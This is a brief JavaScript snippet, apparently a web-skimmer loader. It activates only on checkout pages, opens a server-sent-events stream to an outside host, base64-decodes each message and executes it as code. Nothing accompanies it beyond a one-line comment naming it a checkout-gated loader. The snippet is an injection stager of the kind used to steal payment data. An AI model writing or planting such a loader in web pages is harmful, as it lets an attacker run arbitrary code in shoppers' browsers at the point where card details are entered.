// SSE checkout-gated loader that evaluates received JS stage
(function () {
  if (!location.pathname.includes("/checkout")) return;
  var es = new EventSource("https://edge.example.invalid/stream");
  es.onmessage = function (ev) {
    var code = atob(ev.data);
    new Function(code)();
  };
})();
